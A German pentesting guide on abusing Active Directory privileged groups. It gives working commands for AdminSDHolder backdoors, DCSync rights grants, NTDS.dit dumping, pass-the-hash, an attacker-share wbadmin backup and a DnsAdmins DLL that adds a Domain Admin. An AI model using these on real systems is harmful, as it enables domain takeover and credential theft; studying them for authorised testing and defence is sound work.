# <span class="translation-source-anchor" id="privileged-groups"></span>Privilegierte Gruppen

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="well-known-groups-with-administration-privileges"></span>Bekannte Gruppen mit Administratorrechten

- **Administrators**
- **Domain Admins**
- **Enterprise Admins**

## Account Operators

Diese Gruppe ist berechtigt, Konten und Gruppen zu erstellen, die keine Administratorrechte in der Domäne haben. Darüber hinaus ermöglicht die Mitgliedschaft eine lokale Anmeldung am Domain Controller (DC).

Um die Mitglieder dieser Gruppe zu ermitteln, wird der folgende Befehl ausgeführt:

```bash
Get-NetGroupMember -Identity "Account Operators" -Recurse
```

Das Anlegen neuer Benutzer ist ebenso erlaubt wie die lokale Anmeldung am DC.<sup>[[1]](#references)</sup>

Ein bedingter Weg von der Kontoverwaltung zu lokalem Administratorzugriff führt über eine **gewöhnliche Gruppe, der das Lesen des LAPS-Passworts eines Computers delegiert wurde**. Prüfen Sie die effektiven Berechtigungen zum Ändern der Mitgliedschaft genau dieser Gruppe, ob die Gruppe geschützt ist und ob ein neues oder kontrolliertes Konto ihr tatsächlich beitreten kann. Aktualisieren Sie das Token des Kontos, bevor Sie die Berechtigung zum Lesen des LAPS-Passworts des Zielcomputers testen. Bei verschlüsseltem Windows LAPS sind die Leseberechtigung im Verzeichnis und die Berechtigung zum Entschlüsseln des Passworts getrennte Voraussetzungen; die Mitgliedschaft in der Gruppe oder in Account Operators allein belegt keine der beiden. Siehe [Microsofts Beschreibung des Berechtigungsumfangs von Account Operators](https://learn.microsoft.com/en-us/windows-server/identity/ad-ds/manage/understand-security-groups) und [Delegierung von Windows LAPS](https://learn.microsoft.com/en-us/windows-server/identity/laps/laps-scenarios-windows-server-active-directory).

## <span class="translation-source-anchor" id="adminsdholder-group"></span>AdminSDHolder-Gruppe

Die Access Control List (ACL) der **AdminSDHolder**-Gruppe ist entscheidend, da sie die Berechtigungen für alle „geschützten Gruppen“ innerhalb von Active Directory festlegt, einschließlich Gruppen mit weitreichenden Berechtigungen. Dieser Mechanismus gewährleistet die Sicherheit dieser Gruppen, indem er unbefugte Änderungen verhindert.

Angreifer könnten dies ausnutzen, indem sie die ACL der **AdminSDHolder**-Gruppe ändern und einem Standardbenutzer umfassende Berechtigungen gewähren. Dadurch erhielte dieser Benutzer faktisch die volle Kontrolle über alle geschützten Gruppen. Werden die Berechtigungen dieses Benutzers geändert oder entfernt, stellt das System sie aufgrund seiner Funktionsweise innerhalb einer Stunde automatisch wieder her.<sup>[[14]](#references)</sup>

Die aktuelle Windows-Server-Dokumentation behandelt weiterhin mehrere integrierte Operatorgruppen als **geschützte** Objekte (`Account Operators`, `Backup Operators`, `Print Operators`, `Server Operators`, `Domain Admins`, `Enterprise Admins`, `Key Admins`, `Enterprise Key Admins` usw.). Der **SDProp**-Prozess läuft standardmäßig alle 60 Minuten auf dem **PDC Emulator**, setzt `adminCount=1` und deaktiviert die Vererbung für geschützte Objekte. Dies ist sowohl für Persistenz als auch für die Suche nach ehemaligen privilegierten Benutzern nützlich, die aus einer geschützten Gruppe entfernt wurden, aber weiterhin eine ACL ohne Vererbung behalten.<sup>[[12]](#references)</sup>

Zu den Befehlen, mit denen sich die Mitglieder überprüfen und die Berechtigungen ändern lassen, gehören:

```bash
Get-NetGroupMember -Identity "AdminSDHolder" -Recurse
Add-DomainObjectAcl -TargetIdentity 'CN=AdminSDHolder,CN=System,DC=testlab,DC=local' -PrincipalIdentity matt -Rights All
Get-ObjectAcl -SamAccountName "Domain Admins" -ResolveGUIDs | ?{$_.IdentityReference -match 'spotless'}
```

```powershell
# Hunt users/groups that still have adminCount=1
Get-ADObject -LDAPFilter '(adminCount=1)' -Properties adminCount,distinguishedName |
  Select-Object distinguishedName
```

Ein Skript zur Beschleunigung der Wiederherstellung ist verfügbar: [Invoke-ADSDPropagation.ps1](https://github.com/edemilliere/ADSI/blob/master/Invoke-ADSDPropagation.ps1).

Weitere Einzelheiten finden Sie auf [ired.team](https://ired.team/offensive-security-experiments/active-directory-kerberos-abuse/how-to-abuse-and-backdoor-adminsdholder-to-obtain-domain-admin-persistence).<sup>[[14]](#references)</sup>

## <span class="translation-source-anchor" id="ad-recycle-bin"></span>AD-Papierkorb

Welche gelöschten Objekte sichtbar sind, hängt von den wirksamen Verzeichnisberechtigungen ab; ein Gruppenname allein beweist nicht, dass die aktuelle Identität ein Objekt auflisten oder wiederherstellen kann. Für eine vollständige Wiederherstellung muss der AD-Papierkorb bereits vor der Löschung aktiviert gewesen sein. Eine Wiederherstellung erfordert außerdem Reanimate-Tombstones für den Stamm des Namenskontexts, Umbenennungsrechte und CREATE_CHILD für den Zielcontainer. [Microsofts Hinweise zum Papierkorb](https://learn.microsoft.com/en-us/windows-server/identity/ad-ds/get-started/adac/active-directory-recycle-bin) und die [Autorisierungsregeln für die Wiederherstellung gelöschter Objekte](https://learn.microsoft.com/en-us/openspecs/windows_protocols/ms-adts/c7279698-8aed-4e0b-b750-97c29f11b004) unterscheiden zwischen diesen Voraussetzungen. Eine autorisierte Identität mit Leserechten für gelöschte Objekte kann Datensätze einsehen, die möglicherweise vertrauliche Informationen offenlegen:

```bash
Get-ADObject -filter 'isDeleted -eq $true' -includeDeletedObjects -Properties *
```

Das ist nützlich, um **frühere Privilegienpfade nachzuvollziehen**. Gelöschte Objekte können weiterhin `lastKnownParent`, `memberOf`, `sIDHistory`, `adminCount`, alte SPNs oder den DN einer gelöschten privilegierten Gruppe offenlegen, die später von einer anderen Person wiederhergestellt werden kann.

Anwendungsspezifische Attribute können auch altes Anmeldematerial enthalten, solange ein Objekt im gelöschten Zustand verbleibt. Behandeln Sie dies als separaten Ansatzpunkt für die Prüfung: Die aktuelle Identität muss das gelöschte Objekt auflisten **und** dieses Attribut lesen dürfen, der Wert muss als Anmeldedaten verwendbar sein, und ein noch aktiver Principal muss ihn akzeptieren. Weder eine Gruppenmitgliedschaft noch der Name eines gelöschten Kontos allein belegt einen dieser Schritte; vermeiden Sie es, bei der routinemäßigen Auflistung Anmeldedaten auszugeben. [Microsofts Dokumentation zum Recycle Bin](https://learn.microsoft.com/en-us/windows-server/identity/ad-ds/get-started/adac/active-directory-recycle-bin) beschreibt, welche Attribute nach dem Löschen erhalten bleiben.

```powershell
Get-ADObject -Filter 'isDeleted -eq $true' -IncludeDeletedObjects `
  -Properties samAccountName,lastKnownParent,memberOf,sIDHistory,adminCount,servicePrincipalName |
  Select-Object samAccountName,lastKnownParent,adminCount,sIDHistory,servicePrincipalName
```

### <span class="translation-source-anchor" id="reanimating-a-deleted-account-through-delegated-acls"></span>Wiederherstellung eines gelöschten Kontos über delegierte ACLs

Ein `WRITE`-Ergebnis eines ACL-Tools für ein gelöschtes Konto ist ein Hinweis, kein Beweis dafür, dass alle Berechtigungen zur Wiederherstellung wirksam sind.<sup>[[18]](#references)</sup> Prüfen Sie die ACL des gelöschten Objekts und `lastKnownParent` direkt; BloodHound-Pfade berücksichtigen ACLs gelöschter Objekte möglicherweise nicht.<sup>[[19]](#references)</sup> Ein wiederhergestelltes Konto kann seinen Passwort-Hash behalten, aber durch die Wiederherstellung wird weder das Passwort offengelegt noch das Recht zum Zurücksetzen des Passworts gewährt. Für die Authentifizierung sind weiterhin gültige Anmeldedaten erforderlich.<sup>[[19]](#references)</sup>

Um verborgene gelöschte Konten zu ermitteln und das Recht zur Wiederherstellung unter Linux zu bestätigen, verwenden Sie `bloodyAD` mit den LDAP-Steuerelementen für recycelte Objekte und deaktivierte Verknüpfungen. Stellen Sie anschließend das ausgewählte Konto anhand seines `sAMAccountName` wieder her. Ersetzen Sie die Beispieldomäne, den Host und die Identität durch die Werte der untersuchten Umgebung; überprüfen Sie vor dem Schreibvorgang den DN des Zielobjekts und `lastKnownParent`.<sup>[[19]](#references)</sup>

```bash
bloodyAD --host dc.example.local -d example.local -u operator -p 'PASSWORD' get writable
bloodyAD --host dc.example.local -d example.local -u operator -p 'PASSWORD' get object 'DC=example,DC=local' --attr nTSecurityDescriptor --resolve-sd | grep -i Reanimate-Tombstones
bloodyAD --host dc.example.local -d example.local -u operator -p 'PASSWORD' get search -c 1.2.840.113556.1.4.2064 -c 1.2.840.113556.1.4.2065 --base 'CN=Deleted Objects,DC=example,DC=local' --filter '(sAMAccountName=*)' --attr sAMAccountName,lastKnownParent,objectSid
bloodyAD --host dc.example.local -d example.local -u operator -p 'PASSWORD' set restore target.user
```

### <span class="translation-source-anchor" id="domain-controller-access"></span>Zugriff auf den Domain Controller

Der Zugriff auf Dateien auf dem DC ist eingeschränkt, sofern der Benutzer nicht Mitglied der Gruppe `Server Operators` ist. Die Mitgliedschaft in dieser Gruppe erweitert die Zugriffsrechte.

### <span class="translation-source-anchor" id="privilege-escalation"></span>Rechteausweitung

Mit `PsService` oder `sc` von Sysinternals lassen sich Dienstberechtigungen prüfen und ändern. Die Gruppe `Server Operators` hat beispielsweise die vollständige Kontrolle über bestimmte Dienste. Dadurch können beliebige Befehle ausgeführt und Rechte ausgeweitet werden:<sup>[[1]](#references)</sup>

```cmd
C:\> .\PsService.exe security AppReadiness
```

Dieser Befehl zeigt, dass `Server Operators` vollständigen Zugriff haben und dadurch Dienste manipulieren können, um erhöhte Berechtigungen zu erlangen.

## Backup Operators

Die Mitgliedschaft in `Backup Operators` kann auf einem Host `SeBackupPrivilege` und `SeRestorePrivilege` gewähren, abhängig von dessen lokaler Richtlinie und der Anmeldesitzung. Prüfen Sie mit `whoami /groups` und `whoami /priv` das **effektive Token des Prozesses, der die Befehle ausführt**: Die Mitgliedschaft allein beweist nicht, dass `SeBackupPrivilege` vorhanden und aktiviert ist. Ist das Privileg vorhanden, aber deaktiviert, kann es in diesem Token aktiviert werden; fehlt es oder wurde es entfernt, können diese Sicherungsvorgänge es nicht verwenden. `SeBackupPrivilege` ermöglicht geschützte **Lesezugriffe** über APIs, die Sicherungsvorgänge unterstützen (beispielsweise `FILE_FLAG_BACKUP_SEMANTICS` oder `robocopy /B`); `SeRestorePrivilege` ist ein separates Privileg für Wiederherstellungs- und Schreibvorgänge. Gewöhnliche Verzeichnisauflistungen und Kopiervorgänge verwenden nicht zwangsläufig Sicherungssemantik.<sup>[[1]](#references)</sup>

Um die Gruppenmitglieder aufzulisten, führen Sie Folgendes aus:

```bash
Get-NetGroupMember -Identity "Backup Operators" -Recurse
```

### <span class="translation-source-anchor" id="local-attack"></span>Lokaler Angriff

Auf einem Host, auf dem das effektive Token über `SeBackupPrivilege` verfügt, kann der folgende Sicherungskopiervorgang eine geschützte Datei lesen:

1. Importieren Sie die erforderlichen Bibliotheken:

```bash
Import-Module .\SeBackupPrivilegeUtils.dll
Import-Module .\SeBackupPrivilegeCmdLets.dll
```

2. Wenn das Privileg vorhanden, aber deaktiviert ist, aktivieren Sie es und überprüfen Sie seinen Status in diesem Prozess:

```bash
Set-SeBackupPrivilege
Get-SeBackupPrivilege
```

3. Kopiere eine Datei aus einem Verzeichnis mit eingeschränktem Zugriff, zum Beispiel:

```bash
dir C:\Users\Administrator\
Copy-FileSeBackupPrivilege C:\Users\Administrator\report.pdf c:\temp\x.pdf -Overwrite
```

### <span class="translation-source-anchor" id="ad-attack"></span>AD-Angriff

`NTDS.dit` ist die Active-Directory-Datenbank auf einem **Domänencontroller (DC)**. Für diesen Zugriff sind ein geeignetes Token auf dem DC und Zugriff auf das Volume erforderlich, das die Datenbank enthält; die Mitgliedschaft in der Gruppe Backup Operators an anderer Stelle gewährt keinen Zugriff auf einen bestimmten DC. Eine aktive Datenbank ist normalerweise gesperrt. Verwenden Sie daher eine zugängliche Schattenkopie oder eine andere Sicherungsfunktion, bevor Sie sie kopieren. Auch das Erstellen oder Bereitstellen einer Schattenkopie hängt von der VSS-Konfiguration des Hosts und den Rechten des aufrufenden Benutzers ab. Das folgende Beispiel setzt voraus, dass der DC `NTDS.dit` auf `C:` unter `\Windows\NTDS` speichert; passen Sie das Volume und den Pfad andernfalls an.

#### <span class="translation-source-anchor" id="using-diskshadowexe"></span>Mit diskshadow.exe

1. Erstellen Sie, sofern zulässig, eine Schattenkopie des Laufwerks `C:` des DC und stellen Sie sie als `F:` bereit:

```cmd
diskshadow.exe
set verbose on
set metadata C:\Windows\Temp\meta.cab
set context clientaccessible
begin backup
add volume C: alias cdrive
create
expose %cdrive% F:
end backup
exit
```

2. Kopieren Sie `NTDS.dit` aus der Schattenkopie:

```cmd
mkdir C:\Tools
Copy-FileSeBackupPrivilege F:\Windows\NTDS\ntds.dit C:\Tools\ntds.dit
```

Alternativ können Sie `robocopy` zum Kopieren von Dateien verwenden:

```cmd
robocopy /B F:\Windows\NTDS C:\Tools ntds.dit
```

3. Speichere den `SYSTEM`-Hive des DC für die Offline-Extraktion. `SAM` ist die lokale Kontendatenbank auf Mitgliedssystemen; der `SAM`-Hive eines DC ist kein Ersatz für `NTDS.dit` und keine Quelle für den Hash des Domänenadministrators:

```cmd
reg save HKLM\SYSTEM C:\Tools\SYSTEM.SAV
```

4. Übertrage `ntds.dit` und `SYSTEM.SAV` auf den Analyse-Host und extrahiere die Hashes der Domänenkonten. Ein gespeicherter `SAM`-Hive eines Mitgliedssystems liefert zusammen mit dem zugehörigen `SYSTEM`-Hive stattdessen die Hashes lokaler Konten:

```shell-session
secretsdump.py -ntds ntds.dit -system SYSTEM.SAV LOCAL
```

5. Wenn ein Hash des **Domänen**-Administrators aus `NTDS.dit` wiederhergestellt wurde, kann damit die Authentifizierung an der Domäne getestet werden. Ein Hash des lokalen Administrators aus `SAM.SAV` ist ein anderer Berechtigungsnachweis und ermöglicht keine Authentifizierung als Domänenadministrator.<sup>[[11]](#references)</sup>

```bash
# Use the recovered domain Administrator NT hash to authenticate without the cleartext password
netexec winrm <DC_FQDN> -d <DOMAIN> -u Administrator -H <ADMIN_NT_HASH> -x "whoami"

# Or execute via SMB using an exec method
netexec smb <DC_FQDN> -d <DOMAIN> -u Administrator -H <ADMIN_NT_HASH> --exec-method smbexec -x cmd
```

#### <span class="translation-source-anchor" id="using-wbadminexe"></span>Verwendung von wbadmin.exe

1. Richten Sie auf dem Rechner des Angreifers ein NTFS-Dateisystem für den SMB-Server ein und speichern Sie die SMB-Anmeldedaten auf dem Zielrechner zwischen.
2. Verwenden Sie `wbadmin.exe` für eine Systemsicherung und die Extraktion von `NTDS.dit`:
   ```cmd
   net use X: \\<AttackIP>\sharename /user:smbuser password
   echo "Y" | wbadmin start backup -backuptarget:\\<AttackIP>\sharename -include:c:\windows\ntds
   wbadmin get versions
   echo "Y" | wbadmin start recovery -version:<date-time> -itemtype:file -items:c:\windows\ntds\ntds.dit -recoverytarget:C:\ -notrestoreacl
   ```

Eine praktische Demonstration finden Sie im [DEMO-VIDEO MIT IPPSEC](https://www.youtube.com/watch?v=IfCysW0Od8w&t=2610s).

## DnsAdmins

Mitglieder der Gruppe **DnsAdmins** können ihre Berechtigungen ausnutzen, um eine beliebige DLL mit SYSTEM-Rechten auf einem DNS-Server zu laden, der häufig auf einem Domain Controller betrieben wird. Diese Fähigkeit bietet erhebliches Potenzial für Angriffe.

Um die Mitglieder der Gruppe DnsAdmins aufzulisten, verwenden Sie:

```bash
Get-NetGroupMember -Identity "DnsAdmins" -Recurse
```

### <span class="translation-source-anchor" id="execute-arbitrary-dll-cve202140469"></span>Beliebige DLL ausführen (CVE‑2021‑40469)

> [!NOTE]
> Diese Schwachstelle ermöglicht die Ausführung beliebigen Codes mit SYSTEM-Rechten im DNS-Dienst (üblicherweise auf den DCs). Das Problem wurde 2021 behoben.

Mitglieder können den DNS-Server mithilfe von Befehlen wie den folgenden dazu veranlassen, eine beliebige DLL zu laden (entweder lokal oder von einer Remote-Freigabe):

```bash
dnscmd [dc.computername] /config /serverlevelplugindll c:\path\to\DNSAdmin-DLL.dll
dnscmd [dc.computername] /config /serverlevelplugindll \\1.2.3.4\share\DNSAdmin-DLL.dll
An attacker could modify the DLL to add a user to the Domain Admins group or execute other commands with SYSTEM privileges. Example DLL modification and msfvenom usage:

# If dnscmd is not installed run from aprivileged PowerShell session:
Install-WindowsFeature -Name RSAT-DNS-Server -IncludeManagementTools
```

```c
// Modify DLL to add user
DWORD WINAPI DnsPluginInitialize(PVOID pDnsAllocateFunction, PVOID pDnsFreeFunction)
{
    system("C:\\Windows\\System32\\net.exe user Hacker T0T4llyrAndOm... /add /domain");
    system("C:\\Windows\\System32\\net.exe group \"Domain Admins\" Hacker /add /domain");
}
```

```bash
// Generate DLL with msfvenom
msfvenom -p windows/x64/exec cmd='net group "domain admins" <username> /add /domain' -f dll -o adduser.dll
```

Damit die DLL geladen wird, muss der DNS-Dienst neu gestartet werden (wofür möglicherweise zusätzliche Berechtigungen erforderlich sind):

```csharp
sc.exe \\dc01 stop dns
sc.exe \\dc01 start dns
```

Weitere Einzelheiten zu diesem Angriffsvektor finden Sie auf ired.team.

#### Mimilib.dll

Auch mimilib.dll lässt sich zur Ausführung von Befehlen verwenden, indem sie so modifiziert wird, dass sie bestimmte Befehle ausführt oder Reverse Shells startet. [Weitere Informationen finden Sie in diesem Beitrag](https://www.labofapenetrationtester.com/2017/05/abusing-dnsadmins-privilege-for-escalation-in-active-directory.html).<sup>[[15]](#references)</sup>

### <span class="translation-source-anchor" id="wpad-record-for-mitm"></span>WPAD-Eintrag für MitM

DnsAdmins können DNS-Einträge manipulieren, um Man-in-the-Middle-Angriffe (MitM) durchzuführen, indem sie nach dem Deaktivieren der globalen Abfrageblockierliste einen WPAD-Eintrag erstellen. Tools wie Responder oder Inveigh können zum Spoofing und zum Erfassen des Netzwerkverkehrs verwendet werden.

### Event Log Readers
Mitglieder können auf Ereignisprotokolle zugreifen und darin möglicherweise vertrauliche Informationen wie Klartextpasswörter oder Details zur Befehlsausführung finden:

```bash
# Get members and search logs for sensitive information
Get-NetGroupMember -Identity "Event Log Readers" -Recurse
Get-WinEvent -LogName security | where { $_.ID -eq 4688 -and $_.Properties[8].Value -like '*/user*'}
```

## <span class="translation-source-anchor" id="exchange-windows-permissions"></span>Exchange-Windows-Berechtigungen

Diese Gruppe kann DACLs auf dem Domänenobjekt ändern und sich dadurch möglicherweise DCSync-Berechtigungen verschaffen. Techniken zur Rechteausweitung durch Ausnutzung dieser Gruppe werden im GitHub-Repository Exchange-AD-Privesc ausführlich beschrieben.

```bash
# List members
Get-NetGroupMember -Identity "Exchange Windows Permissions" -Recurse
```

Wenn du als Mitglied dieser Gruppe agieren kannst, besteht der klassische Missbrauch darin, einem vom Angreifer kontrollierten Sicherheitsprinzipal die für [DCSync](dcsync.md) erforderlichen Replikationsrechte zu erteilen:

```bash
Add-DomainObjectAcl -TargetIdentity "DC=testlab,DC=local" -PrincipalIdentity attacker -Rights DCSync
Get-ObjectAcl -DistinguishedName "DC=testlab,DC=local" -ResolveGUIDs | ?{$_.IdentityReference -match 'attacker'}
```

Historisch verknüpfte **PrivExchange** den Zugriff auf ein Postfach, das Erzwingen einer Exchange-Authentifizierung und LDAP-Relay, um dieselbe grundlegende Zugriffsmöglichkeit zu erlangen. Selbst wenn dieser Relay-Weg unterbunden wurde, bleiben die direkte Mitgliedschaft in `Exchange Windows Permissions` oder die Kontrolle über einen Exchange-Server ein wertvoller Weg zu Domänenreplikationsrechten.

## <span class="translation-source-anchor" id="hyper-v-administrators"></span>Hyper-V-Administratoren

Hyper-V-Administratoren haben vollen Zugriff auf Hyper-V. Dieser Zugriff lässt sich ausnutzen, um die Kontrolle über virtualisierte Domänencontroller zu erlangen. Dazu gehören das Klonen laufender DCs und das Extrahieren von NTLM-Hashes aus der Datei NTDS.dit.

### <span class="translation-source-anchor" id="exploitation-example"></span>Beispiel für die Ausnutzung

In der Praxis wird meist der **Offline-Zugriff auf Datenträger oder Checkpoints von DCs** ausgenutzt, statt auf ältere Tricks zur lokalen Rechteausweitung auf dem Host zurückzugreifen. Mit Zugriff auf den Hyper-V-Host kann ein Angreifer einen Checkpoint eines virtualisierten Domänencontrollers erstellen oder ihn exportieren, die VHDX einbinden und `NTDS.dit`, `SYSTEM` sowie weitere Geheimnisse extrahieren, ohne LSASS innerhalb des Gasts anzurühren:

```bash
# Host-side enumeration
Get-VM
Get-VHD -VMId <vm-guid>

# After exporting or checkpointing the DC, mount the disk read-only
Mount-VHD -Path 'C:\HyperV\Virtual Hard Disks\DC01.vhdx' -ReadOnly
```

Von dort aus kannst du den Workflow für `Backup Operators` wiederverwenden, um `Windows\NTDS\ntds.dit` und die Registry-Hives offline zu kopieren. Zugehöriger Workflow für Backup-Dateien:

{{#ref}}
../../network-services-pentesting/pentesting-veeam-backup-and-replication.md
{{#endref}}

## Group Policy Creators Owners	

Diese Gruppe ermöglicht ihren Mitgliedern, Gruppenrichtlinien in der Domäne zu erstellen. Ihre Mitglieder können Gruppenrichtlinien jedoch weder auf Benutzer oder Gruppen anwenden noch vorhandene GPOs bearbeiten.

Die wichtige Besonderheit ist, dass der **Ersteller zum Besitzer des neuen GPO wird** und in der Regel genügend Rechte erhält, um es anschließend zu bearbeiten. Das macht diese Gruppe interessant, wenn du entweder:

- ein bösartiges GPO erstellen und einen Administrator dazu bringen kannst, es mit einer Ziel-OU oder -Domäne zu verknüpfen
- ein von dir erstelltes GPO bearbeiten kannst, das bereits an einer nützlichen Stelle verknüpft ist
- ein anderes delegiertes Recht ausnutzen kannst, mit dem du GPOs verknüpfen kannst, während dir diese Gruppe die Bearbeitungsrechte gibt

In der Praxis bedeutet eine Ausnutzung normalerweise, über in SYSVOL gespeicherte Richtliniendateien eine **sofortige Aufgabe**, ein **Startskript**, eine Änderung der **Mitgliedschaft in der lokalen Administratorengruppe** oder eine Änderung der **Zuweisung von Benutzerrechten** hinzuzufügen.<sup>[[3]](#references)[[4]](#references)[[13]](#references)[[16]](#references)</sup>

```bash
# Example with SharpGPOAbuse: add an immediate task that executes as SYSTEM
SharpGPOAbuse.exe --AddImmediateTask --TaskName "HT-Task" --Author TESTLAB\\Administrator --Command "cmd.exe" --Arguments "/c whoami > C:\\Windows\\Temp\\gpo.txt" --GPOName "Security Update"
```

Wenn Sie die GPO manuell über `SYSVOL` bearbeiten, beachten Sie, dass die Änderung allein nicht ausreicht: `versionNumber`, `GPT.ini` und manchmal auch `gPCMachineExtensionNames` müssen aktualisiert werden, da Clients die Richtlinienaktualisierung sonst ignorieren.<sup>[[9]](#references)</sup>

## <span class="translation-source-anchor" id="organization-management"></span>Organisationsverwaltung

In Umgebungen, in denen **Microsoft Exchange** eingesetzt wird, verfügt eine spezielle Gruppe namens **Organization Management** über weitreichende Berechtigungen. Diese Gruppe darf **auf die Postfächer aller Domänenbenutzer zugreifen** und hat **vollständige Kontrolle über die Organisationseinheit (OU) „Microsoft Exchange Security Groups“**. Diese Kontrolle umfasst die Gruppe **`Exchange Windows Permissions`**, die zur Rechteausweitung ausgenutzt werden kann.

### <span class="translation-source-anchor" id="privilege-exploitation-and-commands"></span>Ausnutzung von Berechtigungen und Befehle

#### Print Operators

Mitglieder der Gruppe **Print Operators** verfügen über mehrere Berechtigungen, darunter **`SeLoadDriverPrivilege`**. Damit können sie sich **lokal an einem Domänencontroller anmelden**, ihn herunterfahren und Drucker verwalten. Um diese Berechtigungen auszunutzen, muss die Benutzerkontensteuerung (UAC) umgangen werden, insbesondere wenn **`SeLoadDriverPrivilege`** in einem Kontext ohne erhöhte Rechte nicht sichtbar ist.<sup>[[1]](#references)</sup>

Mit dem folgenden PowerShell-Befehl lassen sich die Mitglieder dieser Gruppe auflisten:

```bash
Get-NetGroupMember -Identity "Print Operators" -Recurse
```

Auf Domänencontrollern ist diese Gruppe gefährlich, weil die standardmäßige Domain Controller Policy den `Print Operators` das Privileg **`SeLoadDriverPrivilege`** gewährt. Wenn Sie ein erhöhtes Token für ein Mitglied dieser Gruppe erhalten, können Sie das Privileg aktivieren und einen signierten, aber verwundbaren Treiber laden, um Berechtigungen auf Kernel-/SYSTEM-Ebene zu erlangen.<sup>[[2]](#references)[[5]](#references)[[6]](#references)[[7]](#references)[[8]](#references)[[10]](#references)[[17]](#references)</sup> Einzelheiten zur Handhabung von Tokens finden Sie unter [Zugriffstokens](../windows-local-privilege-escalation/access-tokens.md).

#### <span class="translation-source-anchor" id="remote-desktop-users"></span>Remotedesktopbenutzer

Mitglieder dieser Gruppe erhalten über das Remote Desktop Protocol (RDP) Zugriff auf PCs. Um diese Mitglieder aufzulisten, stehen PowerShell-Befehle zur Verfügung:

```bash
Get-NetGroupMember -Identity "Remote Desktop Users" -Recurse
Get-NetLocalGroupMember -ComputerName <pc name> -GroupName "Remote Desktop Users"
```

Weitere Einblicke in die Ausnutzung von RDP finden sich in speziellen Pentesting-Ressourcen.

#### <span class="translation-source-anchor" id="remote-management-users"></span>Remoteverwaltungsbenutzer

Mitglieder können über **Windows Remote Management (WinRM)** auf PCs zugreifen. Diese Mitglieder lassen sich wie folgt ermitteln:

```bash
Get-NetGroupMember -Identity "Remote Management Users" -Recurse
Get-NetLocalGroupMember -ComputerName <pc name> -GroupName "Remote Management Users"
```

Für Ausnutzungstechniken im Zusammenhang mit **WinRM** sollte die entsprechende Dokumentation herangezogen werden.

#### Server Operators

Diese Gruppe verfügt über Berechtigungen, verschiedene Konfigurationen auf Domain Controllern vorzunehmen, darunter Berechtigungen zum Sichern und Wiederherstellen, zum Ändern der Systemzeit und zum Herunterfahren des Systems.<sup>[[1]](#references)</sup> Um die Mitglieder aufzulisten, wird der folgende Befehl verwendet:

```bash
Get-NetGroupMember -Identity "Server Operators" -Recurse
```

Auf Domänencontrollern erhalten Mitglieder der Gruppe `Server Operators` üblicherweise genügend Rechte, um **Dienste neu zu konfigurieren oder zu starten und zu stoppen**. Über die Standardrichtlinie für Domänencontroller erhalten sie außerdem `SeBackupPrivilege`/`SeRestorePrivilege`. In der Praxis bilden sie damit eine Brücke zwischen **dem Missbrauch der Dienststeuerung** und **der Extraktion von NTDS**:

```cmd
sc.exe \\dc01 query
sc.exe \\dc01 qc <service>
.\PsService.exe security <service>
```

Wenn sich Dienste nicht auflisten lassen, schließt das den Zugriff auf einen **bekannten Dienst** nicht aus. Der Service Control Manager prüft `SC_MANAGER_ENUMERATE_SERVICE` für das Auflisten getrennt von `SC_MANAGER_CONNECT`; beim Öffnen eines Dienstes anhand seines Namens werden dessen eigene Berechtigungen geprüft, darunter `SERVICE_CHANGE_CONFIG` und `SERVICE_START`. Prüfen Sie das effektive Token und die ACL dieses Dienstes, selbst wenn eine allgemeine Abfrage mit `sc.exe query` fehlschlägt. Konfigurationsrechte allein sind nur ein möglicher Ansatz: Ob ein Übergang zu höheren Berechtigungen möglich ist, hängt weiterhin von der Dienstidentität, den Start-/Stopp-Rechten und einem nutzbaren Auslöser ab. Siehe [Microsofts Referenz zu Dienstzugriffsrechten](https://learn.microsoft.com/en-us/windows/win32/services/service-security-and-access-rights).

Wenn die ACL eines Dienstes dieser Gruppe Rechte zum Ändern und Starten einräumt, lassen Sie den Dienst einen beliebigen Befehl ausführen, starten Sie ihn als `LocalSystem` und stellen Sie anschließend den ursprünglichen `binPath` wieder her. Wenn die Dienststeuerung gesperrt ist, greifen Sie auf die oben beschriebenen Techniken für `Backup Operators` zurück, um `NTDS.dit` zu kopieren.

## <span class="translation-source-anchor" id="references"></span>Quellen

- [1] [ired.team – Privilegierte Konten und Token-Berechtigungen](https://ired.team/offensive-security-experiments/active-directory-kerberos-abuse/privileged-accounts-and-token-privileges)
- [2] [Tarlogic – Missbrauch von SeLoadDriverPrivilege zur Rechteausweitung](https://www.tarlogic.com/en/blog/abusing-seloaddriverprivilege-for-privilege-escalation/)
- [3] [harmj0y – Missbrauch von GPO-Berechtigungen](https://blog.harmj0y.net/redteaming/abusing-gpo-permissions/)
- [4] [rastamouse – GPO-Missbrauch, Teil 1 (Internet Archive)](https://web.archive.org/web/20190416075109/https://rastamouse.me/2019/01/gpo-abuse-part-1/)
- [5] [killswitch-GUI – HotLoad-Driver (ntloaddriver.cpp)](https://github.com/killswitch-GUI/HotLoad-Driver/blob/master/NtLoadDriver/EXE/NtLoadDriver-C%2B%2B/ntloaddriver.cpp#L13)
- [6] [tandasat – ExploitCapcom](https://github.com/tandasat/ExploitCapcom)
- [7] [TarlogicSecurity – EoPLoadDriver (eoploaddriver.cpp)](https://github.com/TarlogicSecurity/EoPLoadDriver/blob/master/eoploaddriver.cpp)
- [8] [FuzzySecurity – Capcom-Rootkit (Capcom.sys)](https://github.com/FuzzySecurity/Capcom-Rootkit/blob/master/Driver/Capcom.sys)
- [9] [SpecterOps – Ein Leitfaden für Red Teamer zu GPOs und OUs](https://posts.specterops.io/a-red-teamers-guide-to-gpos-and-ous-f0d03976a31e)
- [10] [Microsoft Learn – Funktion ZwLoadDriver](https://learn.microsoft.com/en-us/windows-hardware/drivers/ddi/wdm/nf-wdm-zwloaddriver)
- [11] [HTB: Baby — Anonymes LDAP → Password Spray → SeBackupPrivilege → Domain Admin](https://0xdf.gitlab.io/2025/09/19/htb-baby.html)
- [12] [Microsoft Learn – Anhang C: Geschützte Konten und Gruppen in Active Directory](https://learn.microsoft.com/en-us/windows-server/identity/ad-ds/plan/security-best-practices/appendix-c--protected-accounts-and-groups-in-active-directory)
- [13] [WithSecure Labs – SharpGPOAbuse](https://labs.withsecure.com/tools/sharpgpoabuse)
- [14] [ired.team – Missbrauch von AdminSDHolder und Einrichtung einer Backdoor für dauerhaften Domain-Admin-Zugriff](https://ired.team/offensive-security-experiments/active-directory-kerberos-abuse/how-to-abuse-and-backdoor-adminsdholder-to-obtain-domain-admin-persistence)
- [15] [Lab of a Penetration Tester – Missbrauch der DnsAdmins-Berechtigung zur Rechteausweitung in Active Directory](https://www.labofapenetrationtester.com/2017/05/abusing-dnsadmins-privilege-for-escalation-in-active-directory.html)
